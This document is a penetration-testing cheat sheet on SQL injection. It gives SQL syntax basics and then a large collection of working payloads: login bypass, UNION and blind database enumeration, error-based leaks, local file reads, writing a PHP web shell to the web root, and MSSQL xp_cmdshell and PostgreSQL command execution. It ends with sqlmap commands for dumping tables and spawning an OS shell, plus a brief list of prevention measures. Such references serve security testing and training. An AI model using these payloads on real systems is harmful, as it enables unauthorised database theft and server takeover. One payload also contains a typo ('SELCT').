### What is It:
Structured Query Language (SQL) Injection attacks exploit improper input validation vulnerabilities in web application database queries. Attackers typically use SQL injection attacks to leak internal database information, bypass authentication, and even escalate privileges. SQL injection attacks are only successful if attackers can break out of the execution query and create their own to achieve their objectives.

#### Basic MySQL Commands

| Command                | Purpose                                       |
| ---------------------- | --------------------------------------------- |
| `mysql -u USER -p`     | MySQL Server Authentication Command           |
| SHOW DATABASES;        | Displays all current databases                |
| SHOW TABLES;           | Displays all current tables within a database |
| DESCRIBE (table_name); | Displays table structure                      |

#### SQL Language Basics

| Statement                                                    | Purpose                                                                                                  |
| ------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------- |
| INSERT INTO table_name(column_names) VALUES (column_values); | Add records to a table                                                                                   |
| SELECT (column_name) FROM table_name;                        | Retrieves data from specific tables                                                                      |
| DROP TABLE table_name;                                       | Removes tables or databases from the server                                                              |
| ALTER TABLE table_name ACTION;                               | Alters the table using the specified action from ADD, RENAME, MODIFY, DROP                               |
| UPDATE table_name SET column_name=value, WHERE condition     | Changes a table's properties                                                                             |
| ORDER BY column_name                                         | Sorts the results of a table by a specified column or condition                                          |
| LIMIT count                                                  | Limits the results of queries by a specified amount                                                      |
| WHERE condition                                              | Filters results of queries with specific conditions                                                      |
| LIKE 'text'                                                  | Matches records conforming to a specified pattern                                                        |
| %                                                            | Wildcard                                                                                                 |
| *                                                            | Everything                                                                                               |
| _                                                            | Exactly one character                                                                                    |
| AND (&&)                                                     | Logical AND operator, evaluates to true or false                                                         |
| OR (\|\|)                                                    | Logical OR operator, evaluates to true if at least one condition is true                                 |
| NOT (!)                                                      | Logical NOT operator, evaluates to the opposite condition                                                |
| UNION SELECT column_name1, column_name2 FROM table_name      | Joins the data from two or more tables into one output, must be the same number of columns across tables |

### How to Find It
You can find SQLi using common special SQL characters that break out of input queries. These will usually display internal or SQL application errors if successful.


| Payload | URL-Encoded Form |
| ------- | ---------------- |
| '       | %27              |
| "       | %22              |
| #       | %23              |
| ;       | %3B              |
| )       | %29              |

### How to Exploit it:
There are a variety of ways to exploit SQLi to retrieve database information, authentication bypasses, and even remote code execution. 

| Payload                                                                                                                                      | Description                                                                                                                            |
| -------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------- |
| `' OR 1=1-- -`                                                                                                                               | Authentication bypass that evaluates to always true                                                                                    |
| `test'-- -`                                                                                                                                  | Authentication bypass using comments                                                                                                   |
| `test' UNION SELECT column_name, 2, 3, 4 from table_name-- -`                                                                                | Database enumeration via UNION injection. requires same number of columns                                                              |
| `test' ORDER BY number-- -`                                                                                                                  | Leaks amount of columns in current DB table, run until you get an error, once you get an error the table has number-1 columns          |
| `test' UNION SELECT @@version,2,3,4-- -`                                                                                                     | Leaks internal DB version, useful for finding which column is printed so it can be used for injection, can replace any number position |
| `test' UNION SELECT 1,schema_name,3,4 FROM INFORMATION_SCHEMA.SCHEMATA-- -`                                                                  | Leaks list of databases in DB server                                                                                                   |
| `test' UNION SELECT 1,TABLE_NAME,TABLE_SCHEMA,4 FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='database_name'-- -`                       | Leaks list of tables within specified database                                                                                         |
| `test' UNION SELECT 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA FROM INFORMATION_SCHEMA.COLUMNS WHERE table_name='table_name'-- -`                 | Leaks list of columns within specified table                                                                                           |
| `test' UNION SELECT 1,column1,column2,4 FROM table_name.column_name-- -`                                                                     | Leaks data from specified columns within a specified table                                                                             |
| `test' UNION SELCT 1,user(),3,4-- -`                                                                                                         | Displays current DB user                                                                                                               |
| `test' UNION SELECT 1,super_priv,3,4 FROM mysql.user-- -`                                                                                    | If `Y` you have privileged access, if `N` you don't                                                                                    |
| `test' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges-- -`                                               | This displays different actions the accessible DB user can perform, including FILE, which is needed for RCE                            |
| `test' UNION SELECT 1,LOAD_FILE("path/to/file/"),3,4-- -`                                                                                    | Read local files on DB server                                                                                                          |
| `test' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables WHERE variable_name="secure_file_priv"-- -` | Displays current write permissions for DB user, blank=full access, set=set to specified amount, NULL=no permissions<br>                |
| `test' UNION SELECT 1,'file_contents',3,4 INTO OUTFILE '/path/to/web/root/file_name'-- -`                                                    | Writes new files to web root                                                                                                           |
| `test' UNION SELECT "",'<?php system($_REQUEST[0]); ?>', "", "" INTO OUTFILE '/path/to/web/root/shell.php'-- -`                              | Writes a web shell to the root web directory                                                                                           |

#### Blind SQL Injection (Boolean & Time-Based)
When the application returns no query output and no SQL errors, UNION and error-based extraction won't work. You instead infer data one character at a time by asking true/false questions and watching for a difference in the response (boolean-based) or a deliberate delay (time-based).
| Payload                                                                              | Description                                                        |
| ------------------------------------------------------------------------------------ | ----------------------------------------------------------------- |
| `' AND 1=1-- -` vs `' AND 1=2-- -`                                                   | Boolean baseline, compare the true vs false response              |
| `' AND SUBSTRING((SELECT database()),1,1)='a'-- -`                                   | Boolean extraction, test each character position                  |
| `' AND ASCII(SUBSTRING((SELECT database()),1,1))>100-- -`                            | Boolean binary search, halve the ASCII range each request         |
| `' AND SLEEP(5)-- -`                                                                 | Time-based confirmation (MySQL), response hangs ~5s if injectable |
| `' AND IF(1=1,SLEEP(5),0)-- -`                                                       | Time-based conditional baseline                                   |
| `' AND IF(ASCII(SUBSTRING((SELECT database()),1,1))>100,SLEEP(5),0)-- -`             | Time-based extraction, delay means the condition was true         |

#### Error-Based Extraction (MySQL)
When errors are displayed but UNION output isn't reflected, force the data into the error message itself.

| Payload                                                                        | Description                        |
| ------------------------------------------------------------------------------ | ---------------------------------- |
| `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- -`                    | Leak data inside an XPath error    |
| `' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version())),1)-- -`                      | Alternative error-based leak       |

#### DBMS-Specific Syntax (MSSQL / PostgreSQL / Oracle)
The notes above assume MySQL. Use the below payloads in other DBMS contexts.

| Task                     | MSSQL                                             | PostgreSQL                                             | Oracle                                        |
| ------------------------ | ------------------------------------------------- | ------------------------------------------------------ | --------------------------------------------- |
| Time delay               | `WAITFOR DELAY '0:0:5'`                            | `SELECT pg_sleep(5)`                                   | `dbms_pipe.receive_message(('a'),5)`          |
| String concat            | `'a'+'b'`                                          | `'a'\|\|'b'`                                            | `'a'\|\|'b'`                                   |
| Comment                  | `--` or `/* */`                                   | `--` or `/* */`                                        | `--`                                          |
| Current user             | `SELECT SYSTEM_USER`                              | `SELECT current_user`                                  | `SELECT user FROM dual`                        |
| Stacked-query RCE        | `; EXEC xp_cmdshell 'whoami'-- -`                 | `; COPY cmd_exec FROM PROGRAM 'id'-- -`                | (limited, use `dbms_scheduler`)               |

For MSSQL, enable the command shell first if disabled: `; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -`. For PostgreSQL RCE, create the staging table first: `; CREATE TABLE cmd_exec(output text); COPY cmd_exec FROM PROGRAM 'id';-- -`.

### How to Prevent It:
There are five primary SQLi prevention mechanisms that can be established to remediate or patch most SQLi vulnerabilities.

1. Input Sanitization -  process of cleaning, filtering, and transforming untrusted user input before it reaches a database query that can execute SQL commands
2. Input Validation - the practice of verifying that incoming user data strictly conforms to expected formats, types, and constraints before it reaches database queries
3. User Privileges - database users should be configured with the least necessary permissions to perform duties, disabling local administrator or privileged accounts is also ideal if not necessary
4. Web Application Firewall - an web application security solution that scans incoming HTTP requests for signs of SQLi based on signature matches, blocks malicious requests before they reach the web application
5. Parameterized Queries - separates user input directly from database queries, escapes special characters inputted in user data and passes input along to ensure availability and functionality

#### Testing with SQLMap

| Command                                                                                                       | Purpose                                    |
| ------------------------------------------------------------------------------------------------------------- | ------------------------------------------ |
| `sqlmap -u "http://www.example.com/vuln.php?id=1" --batch`                                                    | No user input requests                     |
| `sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'`                                                  | POST method with specified injection point |
| `sqlmap -r req.txt`                                                                                           | HTTP Request File Input                    |
| `--cookie='PHPSESSID=COOKIE'`                                                                                 | Specifies Cookie Header                    |
| `sqlmap -u "http://www.target.com/vuln.php?id=1" --batch -t /tmp/traffic.txt`                                 | Store traffic in an output file            |
| `sqlmap -u "http://www.target.com/vuln.php?id=1" -v NUMBER --batch`                                           | Specify verbosity level                    |
| `sqlmap -u www.example.com/?id=1 -v NUMBER --level=NUMBER`                                                    | Specifying level and risk                  |
| `sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba`                      | Basic DB enumeration                       |
| `sqlmap -u "http://www.example.com/?id=1" --tables -D DATABASE_NAME`                                          | Table enumeration                          |
| `sqlmap -u "http://www.example.com/?id=1" --dump -T TABLE_NAME -D DATABASE_NAME -C column1,column2`           | Table/row enumeration                      |
| `sqlmap -u "http://www.example.com/?id=1" --dump -T TABLE_NAME -D DATABASE_NAME --where="name LIKE 'f%'"`     | Conditional enumeration                    |
| `sqlmap -u "http://www.example.com/?id=1" --schema`                                                           | Database schema enumeration                |
| `sqlmap -u "http://www.example.com/?id=1" --search -T TABLE_NAME`                                             | Searching for data                         |
| `sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=TOKEN" --csrf-token="csrf-token"`                | Anti-CSRF token bypass                     |
| `sqlmap --list-tampers`                                                                                       | Tamper scripts                             |
| `sqlmap -u "http://www.example.com/case1.php?id=1" --is-dba`                                                  | DBA Privileges check                       |
| `sqlmap -u "http://www.example.com/?id=1" --file-read "/path/to/file"`                                        | Reading local files                        |
| `sqlmap -u "http://www.example.com/?id=1" --file-write "shell.php" --file-dest "/path/to/web/root/shell.php"` | Writing local files                        |
| `sqlmap -u "http://www.example.com/?id=1" --os-shell`                                                         | Spawning an OS shell                       |
